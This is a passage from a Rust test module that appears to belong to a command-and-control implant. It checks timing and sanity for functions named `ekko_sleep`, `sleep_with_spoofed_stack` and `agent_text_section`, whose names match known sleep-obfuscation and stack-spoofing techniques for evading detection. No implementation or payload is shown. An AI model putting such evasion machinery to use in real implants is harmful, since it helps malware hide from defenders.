                dst.as_mut_ptr() as *mut std::ffi::c_void,
                src.as_ptr() as *const std::ffi::c_void,
                src.len(),
            );
        }
        assert_eq!(&dst[..src.len()], &src[..]);
    }

    #[test]
    fn std_sleep_ms_actually_sleeps() {
        let start = std::time::Instant::now();
        std_sleep_ms(20);
        assert!(start.elapsed() >= std::time::Duration::from_millis(5));
    }

    // ── agent_text_section ────────────────────────────────────────────────

    #[cfg(not(target_os = "windows"))]
    #[test]
    fn returns_none_on_non_windows() {
        assert!(agent_text_section().is_none());
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn returns_some_on_windows() {
        let result = agent_text_section();
        assert!(result.is_some(), ".text section should be found in the test binary");
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn text_section_pointer_is_non_null() {
        let (ptr, _) = agent_text_section().unwrap();
        assert!(!ptr.is_null());
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn text_section_size_is_plausible() {
        let (_, size) = agent_text_section().unwrap();
        // Any real binary has at least a few KiB of executable code.
        assert!(size > 1024, ".text should be > 1 KiB, got {size} bytes");
        // Guard against wildly wrong values (> 512 MiB would be a bug).
        assert!(size < 512 * 1024 * 1024, ".text size suspiciously large: {size}");
    }

    #[cfg(target_os = "windows")]
    #[test]
    fn text_section_is_deterministic() {
        // Two calls on the same binary must return the same VA and size.
        assert_eq!(agent_text_section(), agent_text_section());
    }

    // ── ekko_sleep ────────────────────────────────────────────────────────

    #[test]
    fn ekko_sleep_zero_returns_immediately() {
        // duration_ms = 0 has an explicit early-return guard.
        let start = Instant::now();
        ekko_sleep(0);
        assert!(
            start.elapsed() < Duration::from_secs(1),
            "ekko_sleep(0) should return immediately, took {:?}",
            start.elapsed()
        );
    }

    #[test]
    fn ekko_sleep_short_duration_completes() {
        // Verify it actually sleeps for approximately the requested duration
        // and does not hang indefinitely.
        let ms: u64 = 50;
        let start = Instant::now();
        ekko_sleep(ms as u32);
        let elapsed = start.elapsed();
        // Generous lower bound for heavily loaded CI schedulers.
        assert!(
            elapsed >= Duration::from_millis(ms / 2),
            "ekko_sleep({ms}) returned too early: {elapsed:?}"
        );
        // Upper bound: should not take more than 10 s for a 50 ms sleep.
        assert!(
            elapsed < Duration::from_secs(10),
            "ekko_sleep({ms}) took too long: {elapsed:?}"
        );
    }

    // ── sleep_with_spoofed_stack ──────────────────────────────────────────

    #[test]
    fn spoofed_stack_zero_does_not_hang() {
        let start = Instant::now();
        sleep_with_spoofed_stack(0);
        assert!(
            start.elapsed() < Duration::from_secs(1),
            "sleep_with_spoofed_stack(0) should return immediately"
        );
    }

    #[test]
    fn spoofed_stack_short_duration_completes() {
        let ms: u64 = 30;
        let start = Instant::now();
        sleep_with_spoofed_stack(ms as u32);
        let elapsed = start.elapsed();
        assert!(
            elapsed >= Duration::from_millis(ms / 2),
            "sleep_with_spoofed_stack({ms}) returned too early: {elapsed:?}"
        );
        assert!(
            elapsed < Duration::from_secs(10),
            "sleep_with_spoofed_stack({ms}) took too long: {elapsed:?}"
        );
    }

    #[test]
    fn spoofed_stack_sleep_is_nonzero_for_nonzero_duration() {
        // Even on a very fast machine, sleeping 20 ms should take > 5 ms.
        let start = Instant::now();
        sleep_with_spoofed_stack(20);
        assert!(
            start.elapsed() >= Duration::from_millis(5),
            "should have slept at least 5 ms"
        );
    }

}
